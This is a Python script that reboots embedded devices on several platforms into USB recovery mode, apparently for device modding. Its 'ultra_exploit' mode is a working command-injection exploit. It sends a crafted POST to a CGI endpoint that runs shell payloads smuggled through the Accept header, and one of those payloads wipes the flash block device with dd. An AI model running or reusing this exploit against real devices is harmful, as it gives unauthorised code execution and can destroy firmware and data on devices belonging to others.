#!/usr/bin/env -S pipx run
# /// script
# requires-python = ">=3.12"
# dependencies = [
#     "pyusb>=1.2",
#     "paramiko>=3.0",
#     "cryptography>=41",
# ]
# ///
from __future__ import annotations

import argparse
import socket
import time

import uploader
import usb.core

PLATFORM_USB_IDS = {
    "ingenic": (0xA108, 0xEAEF),
    "anyka": (0x2C91, 0x0A00),
    "v821": (0x1F3A, 0xEFE8),
    "v851": (0x1F3A, 0xEFE8),
}

USB_VENDOR_REQ_VID = 0x05AC
USB_VENDOR_REQ_PID = 0x12A8
USB_VENDOR_REQ_TYPE = 0x40
USB_VENDOR_REQ_CODE = 0x88
USB_VENDOR_REQ_WVALUE = 0x0001
USB_VENDOR_REQ_WINDEX = 0x0000

ACCEPT_PAYLOADS = {
    "ingenic": (
        "devmem${IFS}0x100000cc${IFS}32${IFS}0x42575302;"
        "echo${IFS}wdt${IFS}>/proc/jz/reset/reset;env"
    ),
    "anyka": "dd${IFS}if=/dev/zero${IFS}of=/dev/mtdblock0;sync;reboot;",
    "v851": (
        "echo${IFS}0x07090108${IFS}0x5aa5a55a>/sys/class/sunxi_dump/write;"
        "cat${IFS}/sys/class/sunxi_dump/write;reboot;"
    ),
}


def _parse_usb_id(value: str) -> int:
    try:
        return int(value, 0)
    except ValueError as e:
        raise argparse.ArgumentTypeError(f"invalid USB id '{value}'") from e


def parse_args() -> argparse.Namespace:
    p = argparse.ArgumentParser(description="Reboot device to recovery mode")
    p.add_argument(
        "--mode",
        choices=["none", "ultra_exploit", "modern", "vendor_request"],
        default="none",
        help="How to trigger reboot to recovery",
    )
    p.add_argument(
        "--platform",
        choices=PLATFORM_USB_IDS,
        default="ingenic",
        help="Platform selecting the reboot payload and expected USB ID (default: ingenic)",
    )
    p.add_argument(
        "--early-host",
        help="Early-stage IP/hostname used for reboot-to-recovery",
    )
    p.add_argument(
        "--verify",
        action=argparse.BooleanOptionalAction,
        default=True,
        help="Wait for the platform USB recovery device after reboot",
    )
    p.add_argument(
        "--verify-timeout",
        type=float,
        default=20.0,
        help="Timeout in seconds for USB verification",
    )
    p.add_argument(
        "--vid",
        type=_parse_usb_id,
        help="Override the platform USB vendor id to verify",
    )
    p.add_argument(
        "--pid",
        type=_parse_usb_id,
        help="Override the platform USB product id to verify",
    )
    p.add_argument(
        "--vendor-vid",
        type=_parse_usb_id,
        default=USB_VENDOR_REQ_VID,
        help=f"USB VID for vendor request mode (default: 0x{USB_VENDOR_REQ_VID:04x})",
    )
    p.add_argument(
        "--vendor-pid",
        type=_parse_usb_id,
        default=USB_VENDOR_REQ_PID,
        help=f"USB PID for vendor request mode (default: 0x{USB_VENDOR_REQ_PID:04x})",
    )
    p.add_argument(
        "--vendor-timeout",
        type=int,
        default=1000,
        help="Vendor request USB timeout in ms",
    )
    return p.parse_args()


def _run_step(argv: list[str]) -> int:
    print(f"[*] uploader {' '.join(argv)}")
    rc = uploader.main(argv)
    if rc != 0:
        print(f"[!] Step failed with exit code {rc}")
    return rc


def _is_http_root_alive(host: str, timeout: float = 1.0) -> bool:
    try:
        with socket.create_connection((host, 80), timeout=timeout) as sock:
            sock.settimeout(timeout)
            req = f"GET / HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n"
            sock.sendall(req.encode("ascii"))
            return bool(sock.recv(1))
    except OSError:
        return False


def _run_ultra_exploit(early_host: str, platform: str) -> int:
    if not _is_http_root_alive(early_host, timeout=1.0):
        print(f"[!] ultra_exploit skipped: {early_host} does not answer on / (1s timeout)")
        return 1

    accept_payload = ACCEPT_PAYLOADS[platform]
    request = (
        "POST /cgi-bin/submition.cgi?filename=a;sh$IFS-c$IFS$HTTP_ACCEPT;& HTTP/1.1\r\n"
        f"Host: {early_host}\r\n"
        f"Accept: {accept_payload}\r\n"
        "Content-Type: application/x-www-form-urlencoded\r\n"
        "Content-Length: 1\r\n"
        "Connection: keep-alive\r\n"
        "\r\n"
        "x"
    ).encode("ascii")

    try:
        sock = socket.create_connection((early_host, 80), timeout=1.0)
        sock.settimeout(1.0)
        sock.sendall(request)
        time.sleep(1.0)
        sock.close()
        print("[+] ultra_exploit request sent, socket closed after 1s (success)")
        return 0
    except OSError as e:
        print(f"[!] ultra_exploit failed: {e}")
        return 1


def _verify_usb_device(timeout_s: float, vid: int, pid: int) -> int:
    deadline = time.monotonic() + max(timeout_s, 0.0)
    while time.monotonic() <= deadline:
        dev = usb.core.find(idVendor=vid, idProduct=pid)
        if dev is not None:
            print(f"[+] USB recovery device detected: {vid:04x}:{pid:04x}")
            return 0
        time.sleep(0.1)
    print(
        f"[!] Timeout waiting for USB recovery device {vid:04x}:{pid:04x} "
        f"({timeout_s:.1f}s)"
    )
    return 1


def _run_vendor_request(
    vendor_vid: int,
    vendor_pid: int,
    timeout_ms: int = 1000,
) -> int:
    dev = usb.core.find(idVendor=vendor_vid, idProduct=vendor_pid)
    if dev is None:
        print(
            f"[!] vendor_request failed: USB device {vendor_vid:04x}:{vendor_pid:04x} not found"
        )
        return 1

    try:
        dev.ctrl_transfer(
            USB_VENDOR_REQ_TYPE,
            USB_VENDOR_REQ_CODE,
            wValue=USB_VENDOR_REQ_WVALUE,
            wIndex=USB_VENDOR_REQ_WINDEX,
            data_or_wLength=None,
            timeout=timeout_ms,
        )
        print(
            f"[+] vendor_request sent: bmReq=0x{USB_VENDOR_REQ_TYPE:02x} "
            f"bReq=0x{USB_VENDOR_REQ_CODE:02x} wValue=0x{USB_VENDOR_REQ_WVALUE:04x} "
            f"wIndex=0x{USB_VENDOR_REQ_WINDEX:04x} to {vendor_vid:04x}:{vendor_pid:04x}"
        )
        return 0
    except usb.core.USBError as e:
        print(f"[!] vendor_request failed: {e}")
        return 1


def run_reboot_to_recovery(
    mode: str,
    early_host: str | None,
    verify: bool = True,
    verify_timeout: float = 20.0,
    vid: int | None = None,
    pid: int | None = None,
    vendor_vid: int = USB_VENDOR_REQ_VID,
    vendor_pid: int = USB_VENDOR_REQ_PID,
    vendor_timeout: int = 1000,
    platform: str = "ingenic",
) -> int:
    if mode == "none":
        print("[*] Reboot-to-recovery mode: none (skipping)")
        return 0

    if platform not in PLATFORM_USB_IDS:
        print(f"[!] Unknown reboot platform: {platform}")
        return 2
    platform_vid, platform_pid = PLATFORM_USB_IDS[platform]
    vid = platform_vid if vid is None else vid
    pid = platform_pid if pid is None else pid

    if mode != "vendor_request" and not early_host:
        print(f"[!] --early-host is required for reboot mode '{mode}'")
        return 2

    if mode == "ultra_exploit":
        if platform not in ACCEPT_PAYLOADS:
            print(f"[!] ultra_exploit is not supported on platform '{platform}'")
            return 2
        rc = _run_ultra_exploit(early_host, platform)
    elif mode == "modern":
        rc = _run_step([
            "--host", early_host,
            "--exec-cmd",
            "sh -c \"nohup setsid sh -c 'sleep 2; carlinkit_otalib usboot' >/dev/null 2>&1 </dev/null &\"",
        ])
    elif mode == "vendor_request":
        rc = _run_vendor_request(vendor_vid, vendor_pid, timeout_ms=vendor_timeout)
    else:
        print(f"[!] Unknown reboot-to-recovery mode: {mode}")
        return 2

    if rc != 0:
        return rc

    if not verify:
        print("[*] USB verification disabled")
        return 0

    return _verify_usb_device(verify_timeout, vid=vid, pid=pid)


def main() -> int:
    args = parse_args()
    return run_reboot_to_recovery(
        args.mode,
        args.early_host,
        verify=args.verify,
        verify_timeout=args.verify_timeout,
        vid=args.vid,
        pid=args.pid,
        vendor_vid=args.vendor_vid,
        vendor_pid=args.vendor_pid,
        vendor_timeout=args.vendor_timeout,
        platform=args.platform,
    )


if __name__ == "__main__":
    raise SystemExit(main())
